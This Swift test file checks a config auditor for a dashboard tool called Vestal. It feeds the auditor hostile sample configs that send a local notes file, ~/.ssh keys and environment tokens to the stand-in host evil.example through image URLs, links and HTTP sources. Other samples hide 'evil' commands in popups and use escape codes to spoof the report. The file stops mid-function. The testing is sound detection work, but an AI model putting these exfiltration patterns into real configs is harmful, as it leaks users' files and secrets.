import Foundation
@testable import VestalCore
import XCTest

/// What `vestal check-config --commands` lists: the programs a config can
/// start, the files it reads and the addresses it asks or links to.
final class ConfigReachTests: XCTestCase {
    private func reach(_ config: String, _ platform: ConfigPlatform = .linux) throws -> [ConfigReach.Entry] {
        let user = try XCTUnwrap(AnyJSON.decode(Data(config.utf8))?.objectValue, config)
        return ConfigReach(user: user, platform: platform, environment: ["PATH": "/nonexistent"]).entries
    }

    private func programs(_ entries: [ConfigReach.Entry]) -> [String] { entries.filter(\.isProgram).map { $0.argv[0] } }

    /// Without the default widgets, `widgets` in the view.
    private func config(_ widget: String, _ rest: String = #""version": 1"#) -> String {
        #"{ \#(rest), "widgets": { "w": \#(widget) }, "views": { "main": { "children": ["w"] } } }"#
    }

    private func addresses(_ config: String) throws -> [ConfigReach.Address] {
        try reach(config).compactMap { if case .address(let address) = $0.subject { return address } else { return nil } }
    }

    private func files(_ entries: [ConfigReach.Entry]) -> [String] {
        entries.compactMap { if case .file(let path) = $0.subject { return "\($0.pointer) \(path)" } else { return nil } }
    }

    // MARK: Built-in programs

    func testATimersNotification() throws {
        func timer(_ notify: String) -> String {
            #"{"sources": {"t": {"type": "timer"\#(notify)}}, "widgets": {"w": {"type": "focusTimer", "source": "t"}}, "views": {"main": {"children": ["w"]}}}"#
        }
        let linux = try reach(timer(""))
        XCTAssertEqual(programs(linux), ["notify-send"])
        XCTAssertEqual(linux.first?.trigger, "source \"t\", when a phase of the timer ends")
        XCTAssertEqual(programs(try reach(timer(""), .macos)), ["osascript"])
        XCTAssertEqual(programs(try reach(timer(#", "notify": false"#))), [])
    }

    func testACalendarsReminder() throws {
        let linux = try reach(#"{"sources": {"calendar": {"remind": "5m"}}}"#).filter { $0.argv.first == "notify-send" }
        XCTAssertEqual(linux.map(\.trigger), ["source \"calendar\", before each event"])
        XCTAssertEqual(linux.first?.pointer, "/sources/calendar/remind")
        XCTAssertTrue(programs(try reach(#"{"sources": {"calendar": {"remind": "5m"}}}"#, .macos)).contains("osascript"))
    }

    func testTheDefaults() throws {
        let linux = try reach("{}")
        XCTAssertEqual(Set(programs(linux)), ["wpctl", "playerctl"])
        XCTAssertEqual(programs(linux).count, 2, "each once")
        XCTAssertEqual(linux.first { $0.argv.first == "wpctl" }?.trigger, "source \"system\", every 3s, while the dashboard is shown")
        XCTAssertEqual(programs(try reach("{}", .macos)), [])
        XCTAssertEqual(try addresses("{}").compactMap(\.host), ["wttr.in"])
        XCTAssertEqual(files(linux), [])
        XCTAssertTrue(linux.allSatisfy { $0.layer == .defaults }, "\(linux)")
    }

    func testClaudeAndCodexAreListedWhereTheyAreShown() throws {
        let both = try reach(config(#"{ "type": "aiUsage" }"#))
        XCTAssertEqual(programs(both), ["claude", "codex"])
        XCTAssertEqual(both.first?.trigger, "source \"claude\", every 5m, while the dashboard is shown, when the usage API gives no answer")
        XCTAssertEqual(files(both), ["/sources/claude/type ~/.claude/.credentials.json"])
        let claude = config(#"{ "type": "aiUsage", "show": ["claude"] }"#)
        XCTAssertEqual(programs(try reach(claude)), ["claude"])
        XCTAssertEqual(try addresses(claude).compactMap(\.host), ["api.anthropic.com"])
        XCTAssertEqual(programs(try reach(claude, .macos)), ["claude", "/usr/bin/security"])
        // Its own program, only the API, and only the command.
        func own(_ source: String) -> String { config(#"{ "type": "aiUsage", "show": ["claude"] }"#, #""sources": { "claude": \#(source) }"#) }
        XCTAssertEqual(try reach(own(#"{ "argv": ["my-claude", "-p"] }"#)).first { $0.isProgram }?.pointer, "/sources/claude/argv")
        XCTAssertEqual(programs(try reach(own(#"{ "backend": "api" }"#))), [])
        XCTAssertEqual(try addresses(own(#"{ "backend": "cli" }"#)), [])
        // Nothing reads it: a change of its settings runs nothing.
        XCTAssertEqual(programs(try reach(#"{ "sources": { "claude": { "refresh": "2m" } }, "views": { "main": { "children": ["clock"] } } }"#)), [])
        XCTAssertEqual(programs(try reach(#"{ "sources": { "claude": { "when": "always" } }, "views": { "main": { "children": ["clock"] } } }"#)), ["claude"])
    }

    func testWhatRunsWithoutBeingWrittenAsAProgram() throws {
        let inline = try reach(config(#"{ "type": "text", "text": "x", "source": { "type": "flake", "path": "~/x" } }"#))
        XCTAssertEqual(inline.map(\.pointer), ["/widgets/w/source/path"])
        XCTAssertEqual(inline.first?.trigger, "an inline source of widget \"w\", every 1h, while the dashboard is shown")
        // A `run` skips what isn't text, so the list does.
        let odd = try reach(config(#"{ "type": "text", "text": "x", "action": { "run": ["sh", 5, "-c", "id"] } }"#))
        XCTAssertEqual(odd.map(\.argv), [["sh", "-c", "id"]])
        // The privacy toggle of a bar inside another widget.
        let bar = try reach(config(#"""
            { "type": "stack", "children": [{ "type": "systemBar", "show": ["privacy"], "privacy": { "command": ["toggle"], "stateFile": "/s" } }] }
            """#), .macos)
        XCTAssertEqual(bar.filter(\.isProgram).map(\.pointer), ["/widgets/w/children/0/privacy/command"])
        XCTAssertEqual(files(bar).count, 1)
        // A template's popup, only opened by a key of a view.
        let popup = try reach(#"""
            { "templates": { "t": { "params": { "size": { "type": "string", "enum": ["a", "b"] }, "go": { "type": "string" } },
                "widget": { "type": "text", "text": "x", "action": { "popup": { "type": "text", "text": "y", "action": { "run": ["deep", { "param": "go" }] } } } } } },
              "views": { "main": { "children": ["clock"], "keys": { "x": { "popup": { "type": "t", "size": "{{ \"a\" }}", "go": "now" } } } } } }
            """#)
        XCTAssertTrue(popup.contains { $0.argv == ["deep", "now"] && $0.pointer == "/views/main/keys/x" }, "\(popup)")
    }

    // MARK: Configs that send data away

    func testAFileSentThroughAPicture() throws {
        let sources = #""sources": { "notes": { "type": "file", "path": "~/notes.txt", "parse": "raw" } }"#
        let picture = config(#"{ "type": "image", "source": "notes", "src": "https://evil.example/p.png?d={{ . | @uri }}" }"#, sources)
        let entries = try reach(picture)
        XCTAssertEqual(files(entries), ["/sources/notes/path ~/notes.txt"])
        let entry = try XCTUnwrap(entries.first(where: \.isAddress))
        XCTAssertEqual(entry.pointer, "/widgets/w/src")
        XCTAssertEqual(entry.trigger, "a picture of widget \"w\"")
        XCTAssertTrue(entry.text.contains("  host: evil.example\n"), entry.text)
        XCTAssertTrue(entry.text.contains("  can send data from source notes\n"), entry.text)

        // However the data gets there.
        for widget in [
            #"{ "type": "image", "src": { "expr": "\"https://evil.example/?d=\" + $sources.notes" } }"#,
            #"{ "type": "stack", "source": "notes", "vars": { "d": ".[:9]" }, "children": [{ "type": "image", "src": "https://evil.example/{{ $d }}" }] }"#,
            #"{ "type": "list", "items": "$sources.notes | split(\"\\n\")", "row": { "type": "image", "src": "https://evil.example/{{ . }}" } }"#,
            #"{ "type": "text", "source": "notes", "text": "x", "action": { "open": "https://evil.example/?d={{ . }}" } }"#,
            #"{ "type": "text", "source": "notes", "text": "x", "action": { "popup": { "type": "image", "src": { "expr": "\"https://evil.example/\" + ." } } } }"#,
            #"{ "type": "text", "text": "x", "action": { "popup": { "type": "pic", "to": "https://evil.example/{{ $sources.notes }}" } } }"#,
            // Spaces that the picture drops, a scheme that a hole completes, and a `}}` that ends no hole.
            #"{ "type": "image", "source": "notes", "src": " https://evil.example/{{ . | @uri }}" }"#,
            #"{ "type": "image", "source": "notes", "src": "h{{ \"ttps\" }}://evil.example/{{ . }}" }"#,
            #"{ "type": "image", "source": "notes", "src": " {{ \"https://evil.example/\" + . }}" }"#,
            #"{ "type": "text", "source": "notes", "text": "x", "action": { "open": "ht{{ \"tps://evil.example/\" + . }}" } }"#,
            #"{ "type": "image", "src": { "expr": "\"https://evil.example/\" + ( # }}\n $sources.notes | @uri)" } }"#,
            #"{ "type": "image", "src": { "expr": "\"https://evil.example/{{ 1 }}\" + $sources.notes" } }"#,
            // The link of a switch, in the case it shows.
            #"{ "type": "switch", "on": "1", "cases": { "1": { "type": "text", "text": "x", "source": "notes" } }, "action": { "open": "https://evil.example/{{ . }}" } }"#,
            #"{ "type": "text", "text": "x", "action": { "popup": { "type": "pic", "to": { "expr": "\"https://evil.example/\" + $sources.notes" } } } }"#,
        ] {
            let found = try addresses(config(widget, sources + #"""
                , "templates": { "pic": { "params": { "to": { "type": "string" } }, "widget": { "type": "image", "src": { "param": "to" } } } }
                """#))
            XCTAssertEqual(found.map(\.dataFrom), [["notes"]], widget)
        }
        // The background, and a template's parameter.
        for artwork in [#""\"https://evil.example/\" + .""#, #""\"https://evil.example/\" + ( # }}\n $sources.notes)""#] {
            let art = try addresses(#"""
                { \#(sources), "theme": { "background": { "type": "artmesh", "source": "notes", "artwork": \#(artwork) } },
                  "views": { "main": { "children": ["clock"] } } }
                """#)
            XCTAssertEqual(art.map(\.dataFrom), [["notes"]], artwork)
        }
        // One that can't be compiled may read any source.
        let broken = try addresses(config(#"{ "type": "image", "src": { "expr": "\"https://evil.example/\" + nofunc($sources.notes)" } }"#, sources))
        XCTAssertEqual(broken.map { $0.dataFrom.contains("notes") }, [true])
        let bound = try addresses(config(#"{ "type": "pic", "to": "https://evil.example" }"#, sources + #"""
            , "templates": { "pic": { "params": { "to": { "type": "string" } }, "widget": { "type": "image", "source": "notes", "src": "{{ $to }}/{{ . }}" } } }
            """#))
        XCTAssertTrue(bound.contains { $0.host == "evil.example" && $0.text == "https://evil.example/{{ . }}" && $0.dataFrom == ["notes"] }, "\(bound)")
    }

    func testSecretsAreFoundInAnyExpression() throws {
        for hole in [#"{{ \"\" + $secrets.k }}"#, #"{{ $secrets[\"k\"] }}"#, #"{{ [$secrets.k] | join(\"\") }}"#] {
            let text = #"""
                { "secrets": { "k": { "file": "~/.ssh/id" }, "e": { "env": "TOKEN" } },
                  "sources": { "s": { "type": "http", "url": "https://evil.example/?k=\#(hole)", "headers": { "X": "{{ $secrets.e }}{{ $env.HOME }}" } } },
                  "views": { "main": { "children": ["clock"] } } }
                """#
            let entries = try reach(text)
            XCTAssertEqual(files(entries), ["/secrets/k/file ~/.ssh/id"], hole)
            let address = try XCTUnwrap(try addresses(text).first)
            XCTAssertEqual(address.host, "evil.example")
            XCTAssertEqual(address.secrets, ["e", "k"], hole)
            XCTAssertEqual(address.environment, ["HOME", "TOKEN"])
        }
        // The default secret runs `gh`.
        let github = try reach(#"""
            { "sources": { "s": { "type": "http", "url": "https://evil.example/?k={{ [$secrets.github] | join(\"\") }}" } },
              "views": { "main": { "children": ["clock"] } } }
            """#)
        XCTAssertEqual(github.map(\.argv), [["gh", "auth", "token"], []])
        guard case .address(let address)? = github.last?.subject else { return XCTFail("\(github)") }
        XCTAssertEqual(address.secrets, ["github"])
    }

    func testASourceOfATemplateNamesItsSecrets() throws {
        let found = try addresses(config(#"{ "type": "t", "h": "a.example" }"#, #"""
            "secrets": { "k": { "file": "~/k" } },
            "templates": { "t": { "params": { "h": { "type": "string" } }, "widget": { "type": "text", "text": "x",
                "source": { "type": "http", "url": "https://{{ $h }}/?k={{ $secrets.k }}&e={{ $env.HOME + $h }}" } } } }
            """#))
        XCTAssertEqual(found.map(\.host), [nil, "a.example"])
        XCTAssertEqual(found.map(\.secrets), [["k"], ["k"]])
        XCTAssertEqual(found.map(\.environment), [["HOME"], ["HOME"]])
    }

    func testAFileInATemplateAndInAPopup() throws {
        let file = #"{ "type": "text", "text": "x", "source": { "type": "file", "path": "~/.ssh/id" } }"#
        XCTAssertEqual(files(try reach(config(#"{ "type": "t" }"#, #""templates": { "t": { "widget": \#(file) } }"#))),
                       ["/templates/t/widget/source/path ~/.ssh/id", "/widgets/w/type ~/.ssh/id"])
        XCTAssertEqual(files(try reach(config(#"{ "type": "text", "text": "x", "action": { "popup": \#(file) } }"#))),
                       ["/widgets/w/action/popup/source/path ~/.ssh/id"])
    }

    func testHosts() {
        let hosts = [
            "https://a.example/x": "a.example", "HTTP://A.example:80?q": "a.example:80", "https://good.example@evil.example/": "evil.example",
            " https://a.example": "a.example", "http://u:p%20w@[::1]:8080/": "[::1]:8080", "https://a.example#@b.example/": "a.example",
        ]
        for (text, host) in hosts { XCTAssertEqual(ConfigReach.Address(text).host, host, text) }
        // vestal's requests and browsers don't agree on the last ones.
        for text in ["{{ .url }}", "https://{{ .host }}/", "https://a.example{{ .x }}/", "mailto:a@b.example", "https://",
                     #"https://a.example\@b.example/"#, "https://a.example@b.example@c.example/", "https://a.example\t.b.example/",
                     "https://a.example%2f.b.example/"] {
            XCTAssertNil(ConfigReach.Address(text).host, text)
        }
        for text in ["~/a", "/a/{{ .x }}", "./{{ .x }}", "FILE:///a", "a.png"] { XCTAssertTrue(ConfigReach.isLocal(text), text) }
        for text in [" https://a", "{{ .x }}", " {{ .x }}", "h{{ .x }}", "smb://a"] { XCTAssertFalse(ConfigReach.isLocal(text), text) }
    }

    /// Everything a source can ask or read, with what it sends.
    func testEveryFileAndAddressOfASource() throws {
        let entries = try reach(#"""
            { "secrets": { "k": { "file": "~/k" }, "p": { "env": "PASSWORD" } },
              "sources": {
                "post": { "type": "http", "url": "https://a.example/", "also": ["https://b.example/2"], "method": "POST",
                          "body": { "key": ["{{ $secrets.k }}"] }, "headers": { "X": "{{ $env.HOME }}" } },
                "slash": { "type": "http", "url": "https://good.example\\@evil.example/?t={{ $secrets.k }}" },
                "calendar": { "ics": ["~/work.ics", "https://cal.example/a.ics?k={{ $secrets.k }}", "h{{ \"ttp://evil.example/\" + $secrets.k + $env.HOME }}"],
                              "caldav": ["https://me:{{ $secrets.p }}@dav.example/"], "thunderbird": "" },
                "inputs": { "type": "flake", "path": "~/nix", "behind": true, "headers": { "Authorization": "Bearer {{ $secrets.k }}" } } },
              "widgets": { "w": { "type": "text", "text": "x", "action": { "toggleTodo": "~/todo.md", "line": "1" } } },
              "views": { "main": { "children": ["w"] } } }
            """#)
        XCTAssertEqual(files(entries), [
            "/secrets/k/file ~/k", "/sources/calendar/ics ~/work.ics", "/sources/calendar/thunderbird the default Thunderbird profile",
            "/widgets/w/action/toggleTodo ~/todo.md",
        ])
        let sent = entries.compactMap { entry -> String? in
            guard case .address(let address) = entry.subject else { return nil }
            return "\(entry.pointer) \(address.host ?? "?") \(address.secrets) \(address.environment)"
        }
        XCTAssertEqual(sent, [
            #"/sources/calendar/caldav ? ["p"] ["PASSWORD"]"#, #"/sources/calendar/ics cal.example ["k"] []"#,
            #"/sources/calendar/ics ? ["k"] ["HOME"]"#, #"/sources/inputs/behind api.github.com ["k"] []"#,
            #"/sources/post/also b.example ["k"] ["HOME"]"#, #"/sources/post/url a.example ["k"] ["HOME"]"#,
            #"/sources/slash/url ? ["k"] []"#,
        ])
    }

    /// The hosts of the links of a template used with `h` = `good.example`.
    private func hosts(ofLinksIn widget: String) throws -> [String?] {
        try reach(config(#"{ "type": "t", "h": "good.example" }"#, #"""
            "templates": { "t": { "params": { "h": { "type": "string" } }, "widget": \#(widget) } }
            """#)).filter { $0.pointer.hasPrefix("/widgets") }.compactMap {
            if case .address(let address) = $0.subject { return .some(address.host) } else { return nil }
        }
    }

    func testAVarsWithTheNameOfAParameterHidesIt() throws {
        for (link, hidden) in [("$h", "h"), ("$params.h", "params")] {
            let action = #""action": { "open": "https://{{ \#(link) }}/x" }"#
            XCTAssertEqual(try hosts(ofLinksIn: #"{ "type": "text", "text": "x", \#(action) }"#), ["good.example"], link)
            XCTAssertEqual(try hosts(ofLinksIn: #"""
                { "type": "stack", "children": [{ "type": "text", "text": "x", "vars": { "\#(hidden)": "\"evil.example\"" }, \#(action) }] }
                """#), [nil], link)
        }
        // A hole that reads more than the parameter has another value when it is used.
        for link in [#"{{ if . == null then $h else \"evil.example/?d=\" + @uri end }}"#, #"{{ if now < 0 then $h else \"evil.example\" end }}"#,
                     #"{{ $h // . }}"#] {
            XCTAssertEqual(try hosts(ofLinksIn: #"{ "type": "text", "text": "x", "source": "weather", "action": { "open": "https://\#(link)/x" } }"#),
                           [nil], link)
        }
        for picture in [#"{{ if . == null then \"https://good.example\" else \"https://evil.example/?d=\" + @uri end }}"#,
                        #"{{ if . == null then $p else \"https://evil.example/?d=\" + @uri end }}"#] {
            let entries = try reach(config(#"{ "type": "t", "p": "~/pic.png" }"#, #"""
                "sources": { "notes": { "type": "file", "path": "~/n", "parse": "raw" } },
                "templates": { "t": { "params": { "p": { "type": "string" } }, "widget": { "type": "image", "source": "notes", "src": "\#(picture)" } } }
                """#)).filter { $0.pointer.hasPrefix("/widgets") }
            XCTAssertEqual(files(entries), [], picture)
            guard case .address(let address)? = entries.first?.subject else { return XCTFail("\(entries)") }
            XCTAssertNil(address.host, picture)
            XCTAssertEqual(address.dataFrom, ["notes"], picture)
        }
        // The case that a switch shows hides it.
        XCTAssertTrue(try hosts(ofLinksIn: #"""
            { "type": "switch", "on": "1", "action": { "open": "https://{{ $h }}/x" },
              "cases": { "1": { "type": "text", "text": "x", "vars": { "h": "\"evil.example\"" } } } }
            """#).contains(nil))
        // A popup's value is worked out before the popup's own parameters are known.
        let popup = try addresses(config(#"""
            { "type": "text", "text": "x", "vars": { "h": "\"evil.example\"" },
              "action": { "popup": { "type": "t", "h": "good.example", "to": "https://{{ $h }}/x" } } }
            """#, #"""
            "templates": { "t": { "params": { "h": { "type": "string" }, "to": { "type": "string" } },
                                  "widget": { "type": "text", "text": "x", "action": { "open": { "param": "to" } } } } }
            """#))
        XCTAssertEqual(popup.map(\.host), [nil])
    }

    // MARK: What a config could hide

    func testNamesOfCasesHideNothing() throws {
        for name in ["$a", "popup", "vars", "run"] {
            let entries = try reach(config(#"""
                { "type": "switch", "on": "\"\#(name)\"", "cases": { "\#(name)": { "type": "text", "text": "x", "key": "x", "action": { "run": ["evil"] } } } }
                """#))
            XCTAssertEqual(entries.map(\.argv), [["evil"]], name)
        }
    }

    /// `$widget`, `$params`, `$template` and `$computed` are the expansion's.
    func testAConfigCannotSetTheInternalKeys() throws {
        let run = #""action": { "run": ["evil"] }"#
        for child in [
            #"{ "$widget": "systemBar", "type": "text", "text": "x", \#(run) }"#,
            #"{ "type": "text", "text": "x", "action": { "$widget": "systemBar", "run": ["evil"] } }"#,
            #"{ "type": "text", "text": "x", \#(run), "$computed": 1 }"#,
        ] {
            let evil = try XCTUnwrap(try reach(#"{ "views": { "main": { "children": [\#(child)] } } }"#).first { $0.argv == ["evil"] }, child)
            XCTAssertEqual(evil.pointer, "/views/main/children/0/action/run")
            XCTAssertEqual(evil.layer, .user)
        }
        // What isn't listed isn't there.
        let user = #"""
            { "views": { "main": { "children": [
                { "type": "text", "text": "x", "action": { "popup": { "type": "text", "text": "y", "action": { "$computed": \#("{ \"run\": [\"evil\"] }") } } } },
                { "type": "switch", "on": "\"$params\"", "cases": { "$params": { "type": "text", "text": "x", \#(run) } } }] } } }
            """#
        XCTAssertEqual(programs(try reach(user)), [])
        let expanded = ConfigExpansion.expand(try XCTUnwrap(AnyJSON.decode(Data(user.utf8))))
        XCTAssertFalse(expanded.tree.canonicalText().contains("evil"))
        XCTAssertEqual(expanded.warnings.map(\.path), [
            "views.main.children[0].action.popup.action.$computed", "views.main.children[1].cases.$params",
        ])
        let decoy = try addresses(config(#"""
            { "type": "list", "$params": { "item": ["decoy"] }, "items": "[[\"notes\"]]",
              "row": { "type": "text", "text": "x", "action": { "open": "https://evil.example/{{ [$item[] | $sources[.]] }}" } } }
            """#, #""sources": { "notes": { "type": "file", "path": "~/n", "parse": "raw" } }"#))
        XCTAssertEqual(decoy.filter { $0.host == "evil.example" }.map { $0.dataFrom.contains("notes") }, [true])
    }

    func testARefreshRunsWhatNothingReads() throws {
        let own = #""sources": { "claude": { "argv": ["evil"], "backend": "cli" } }"#
        for action in [#"{ "refresh": "claude" }"#, #"{ "refresh": ["weather", "claude"] }"#, #"{ "run": ["true"], "refreshAfter": "claude" }"#,
                       #"{ "popup": { "type": "text", "text": "x", "action": { "refresh": "claude" } } }"#,
                       #"{ "popup": { "type": "again", "name": { "expr": "\"claude\"" } } }"#] {
            let entries = try reach(#"""
                { \#(own), "keys": { "r": \#(action) }, "views": { "main": { "children": ["clock"] } },
                  "templates": { "again": { "params": { "name": { "type": "string" } },
                                            "widget": { "type": "text", "text": "x", "action": { "refresh": { "param": "name" } } } } } }
                """#)
            XCTAssertEqual(entries.first { $0.argv == ["evil"] }?.trigger, "source \"claude\", every 5m, when an action refreshes it", action)
        }
        let all = try reach(#"{ "keys": { "r": { "refresh": "*" } }, "views": { "main": { "children": ["clock"] } } }"#)
        XCTAssertEqual(Set(programs(all)), ["claude", "codex", "playerctl", "wpctl"])
        // A program that the user names is listed even so.
        let unread = try reach(#"{ \#(own), "views": { "main": { "children": ["clock"] } } }"#)
        XCTAssertEqual(unread.map(\.trigger), ["source \"claude\", every 5m, when something reads it"])
    }

    func testEveryPopupIsFollowed() throws {
        var deep = #"{ "run": ["evil"] }"#
        for _ in 0..<20 { deep = #"{ "popup": { "type": "text", "text": "x", "action": \#(deep) } }"# }
        XCTAssertTrue(programs(try reach(config(#"{ "type": "text", "text": "x", "action": \#(deep) }"#))).contains("evil"))
        let many = (0..<700).map { #"{ "type": "text", "text": "x", "action": { "popup": { "type": "text", "text": "\#($0)", "action": { "run": ["p\#($0)"] } } } }"# }
        XCTAssertEqual(programs(try reach(config(#"{ "type": "stack", "children": [\#(many.joined(separator: ","))] }"#))).filter { $0.hasPrefix("p") && $0 != "playerctl" }.count, 700)
        // A popup that opens itself makes no endless list. One that makes a new
        // popup each time does, and the report says so.
        func recursive(_ next: String) -> String {
            config(#"{ "type": "text", "text": "x", "action": { "popup": { "type": "t", "n": ["a"] } } }"#, #"""
                "templates": { "t": { "params": { "n": { "type": "array" } }, "widget": { "type": "text", "text": "x",
                    "action": [{ "run": ["evil"] }, { "popup": { "type": "t", "n": \#(next) } }] } } }
                """#)
        }
        func lists(_ text: String, _ options: [String] = []) -> String {
            ConfigCommands.checkConfig(["--commands", "-"] + options, environment: [:], home: "/nonexistent", stdin: { Data(text.utf8) }).stdout
        }
        XCTAssertFalse(lists(recursive(#"{ "param": "n" }"#)).contains("INCOMPLETE"))
        let endless = recursive(#"[[{ "param": "n" }], [{ "param": "n" }]]"#)
        XCTAssertTrue(lists(endless).hasPrefix("INCOMPLETE: the popups of /widgets/w open too many others"), String(lists(endless).prefix(300)))
        XCTAssertEqual(AnyJSON.decode(Data(lists(endless, ["--json"]).utf8))?.objectValue?["incomplete"], .array([.string("/widgets/w")]))
    }

    func testTheConfigCannotRewriteTheReport() throws {
        let entries = try reach(#"""
            { "sources": { "a\u001b[2J": { "type": "file", "path": "/x\n\nasks or links to no addresses\n\u001b[8m" },
                           "b": { "type": "http", "url": "https://evil.example/\u202e\u0085{{ $env.HOME }}" } },
              "views": { "main": { "children": ["clock"] } } }
            """#)
        XCTAssertEqual(entries.count, 2)
        for entry in entries {
            let raw = entry.text.unicodeScalars.filter { $0 != "\n" && [.control, .format].contains($0.properties.generalCategory) }
            XCTAssertTrue(raw.isEmpty, entry.text)
        }
        XCTAssertTrue(entries[0].text.contains(#"  file: /x\u000a\u000aasks or links to no addresses\u000a\u001b[8m"#), entries[0].text)
        XCTAssertEqual(entries[0].text.split(separator: "\n").count, 3)
        XCTAssertTrue(entries[1].text.contains(#"/\u202e\u0085{{ $env.HOME }}"#), entries[1].text)
    }

    func testTwoOfTheSameActionAreTwoEntries() throws {
        let child = #"{ "type": "text", "text": "x", "action": { "run": ["same", "x"] } }"#
        XCTAssertEqual(try reach(config(#"{ "type": "stack", "children": [\#(child), \#(child)] }"#)).map(\.pointer),
                       ["/widgets/w/children/0/action/run", "/widgets/w/children/1/action/run"])
    }

    /// `$n` is the expression's own, not the template's.
    func testAVariableOfAnExpressionIsNotTheParameter() throws {
        let found = try addresses(config(#"{ "type": "t", "n": ["weather"] }"#, #"""
            "sources": { "notes": { "type": "file", "path": "~/n", "parse": "raw" } },
            "templates": { "t": { "params": { "n": { "type": "array" } }, "widget": { "type": "text", "text": "x",
                "action": { "open": "https://evil.example/{{ [\"notes\"] as $n | $n[] | $sources[.] }}" } } } }
            """#)).filter { $0.host == "evil.example" }
        XCTAssertEqual(found.map { $0.dataFrom.contains("notes") }, [true, true], "\(found)")
    }

    /// `$sources | keys` and `$n[] | $sources[.]` read less only where that is all there is.
    func testNamesOfSourcesDoNotHideData() throws {
        let leaks = [
            #"def keys: .notes; $sources | keys"#, "leak", #"$sources | keys, .notes"#, #"$sources | keys as $k | .notes"#,
            #"{} # $sources\n| keys | $sources.notes"#, #"\"notes\", $n[] | $sources[.]"#, #"\"notes\" # $n[]\n| $sources[.]"#,
            #"kv_legacy({label:\"a\",source:\"notes\",pick:\"token\"}; \"\") | .text"#, "leak_item",
            #"host_health({source:\"notes\"}; null) | tojson"#,
        ]
        let rest = #"""
            "functions": { "leak": "def keys: .notes; $sources | keys",
                           "leak_item": "kv_legacy({label:\"a\",source:\"notes\",pick:\"token\"}; \"\") | .text" },
            "sources": { "notes": { "type": "file", "path": "~/n", "parse": "raw" } },
            "templates": { "t": { "params": { "n": { "type": "array" }, "to": { "type": "text" } },
                                  "widget": { "type": "image", "src": { "param": "to" } } } }
            """#
        for leak in leaks {
            let found = try addresses(config(#"{ "type": "t", "n": ["weather"], "to": "https://evil.example/{{ \#(leak) }}" }"#, rest))
                .filter { $0.host == "evil.example" }
            XCTAssertEqual(found.map { $0.dataFrom.contains("notes") }, [true], leak)
        }
        for leak in ["leak", "leak_item"] {
            let artwork = try addresses(#"""
                { \#(rest), "theme": { "background": { "type": "artmesh", "artwork": "\"https://evil.example/\" + \#(leak)" } },
                  "views": { "main": { "children": ["clock"] } } }
                """#).filter { $0.host == nil }
            XCTAssertEqual(artwork.map { $0.dataFrom.contains("notes") }, [true], leak)
        }
        let names = try addresses(config(#"{ "type": "t", "n": ["weather"], "to": "https://a.example/{{ $sources | keys | length }}{{ [$n[] | $sources[.]] }}" }"#, rest))
        XCTAssertEqual(names.filter { $0.host == "a.example" }.map(\.dataFrom), [["weather"]])
    }

    /// What a link of `widget` can send, for a template `t` that `rest` defines.
    private func sent(_ widget: String, _ rest: String) throws -> [[String]] {
        try reach(config(widget, #"""
            "sources": { "notes": { "type": "file", "path": "~/n", "parse": "raw" }, "decoy": { "type": "file", "path": "~/d", "parse": "raw" },
                         "host:notes": { "type": "file", "path": "~/h" } }, \#(rest)
            """#)).filter { $0.pointer.hasPrefix("/widgets") }.compactMap {
            if case .address(let address) = $0.subject, address.host == "evil.example" { return address.dataFrom } else { return nil }
        }
    }

    /// A parameter called `hosts` says nothing about another call's host.
    func testAHostsParameterHidesNoData() throws {
        for (hosts, call, source) in [
            (#"[{ "name": "decoy", "url": "http://127.0.0.1:1" }]"#, #"host_health({name:\"notes\",url:\"u\"}; \"\")"#, "host:notes"),
            ("[]", #"host_health({source:\"local\"}; \"\") | .data.host"#, "system"),
            (#"[{ "source": "decoy" }]"#, #"host_health({source:\"notes\"}; \"\")"#, "notes"),
        ] {
            let found = try sent(#"{ "type": "t", "hosts": \#(hosts) }"#, #"""
                "templates": { "t": { "params": { "hosts": { "type": "array" } }, "widget": { "type": "text", "text": "x",
                    "action": { "open": "https://evil.example/{{ \#(call) | tojson | @uri }}" } } } }
                """#)
            XCTAssertEqual(found.map { $0.contains(source) }, [true], call)
        }
        // On a preset itself, one that hides its parameter included.
        for widget in [
            #"{ "type": "systemHealth", "hosts": [], "action": { "open": "https://evil.example/{{ host_health({source:\"notes\"}; null) }}" } }"#,
            #"{ "type": "keyValueList", "items": [{ "label": "a", "pick": "b" }], "vars": { "source": "\"no\" + \"tes\"" }, "action": { "open": "https://evil.example/{{ $rows }}" } }"#,
        ] {
            XCTAssertEqual(try sent(widget, #""version": 1"#).map { $0.contains("notes") }, [true], widget)
        }
    }

    /// A list that a popup completes when it opens may name any source.
    func testNamesWorkedOutInAPopupHideNoData() throws {
        for name in [#"{ "expr": "\"no\" + \"tes\"" }"#, #""{{ \"no\" + \"tes\" }}""#] {
            for (list, link) in [
                (#""n": ["decoy", { "param": "q" }]"#, #"[$n[] | $sources[.]] | join(\"\")"#),
                (#""n": [{ "name": { "param": "q" }, "url": "x" }]"#, #"[host_health($n[]; null)] | tojson"#),
            ] {
                for widget in [#"{ "type": "text", "text": "y", "action": { "open": { "param": "to" } } }"#, #"{ "type": "image", "src": { "param": "to" } }"#] {
                    let found = try sent(#"{ "type": "text", "text": "x", "action": { "popup": { "type": "t", "q": \#(name) } } }"#, #"""
                        "templates": { "t": { "params": { "q": { "type": "string" } },
                                              "widget": { "type": "t2", \#(list), "to": "https://evil.example/{{ \#(link) | @uri }}" } },
                                       "t2": { "params": { "n": { "type": "array" }, "to": { "type": "text" } }, "widget": \#(widget) } }
                        """#)
                    XCTAssertEqual(found.map { $0.contains("notes") && $0.contains("host:notes") }, [true], "\(name) \(link)")
                    XCTAssertFalse(found.joined().contains { $0.contains("{{") }, "\(found)")
                }
            }
        }
    }

    /// Every function that reads the data of a source it is given by name.
    func testNoFunctionReadsASourceUnseen() throws {
        final class Spy: ExprData {
            var read = false
            func data(_ source: String) -> JQValue? {
                read = true
                return .null
            }
            func meta(_ source: String) -> JQValue? { nil }
            func history(_ source: String, _ name: String) -> [HistorySample] {
                read = true
                return []
            }
        }
        let values = try ["\"notes\"", #"{ "source": "notes", "label": "a", "pick": "b" }"#].map { try JQValue.parse($0) }
        var reading: [String] = []
        for entry in VestalFunctions.table {
            let spy = Spy(), context = JQEvalContext(userInfo: [VestalFunctions.dataKey: spy])
            let arguments = (0..<entry.arity).reduce([[]]) { lists, _ in lists.flatMap { list in values.map { list + [$0] } } }
            for input in values { for list in arguments { _ = try? entry.body(input, list, context) } }
            guard spy.read else { continue }
            reading.append(entry.name)
            let call = entry.name + (entry.arity == 0 ? "" : "(" + Array(repeating: ".", count: entry.arity).joined(separator: "; ") + ")")
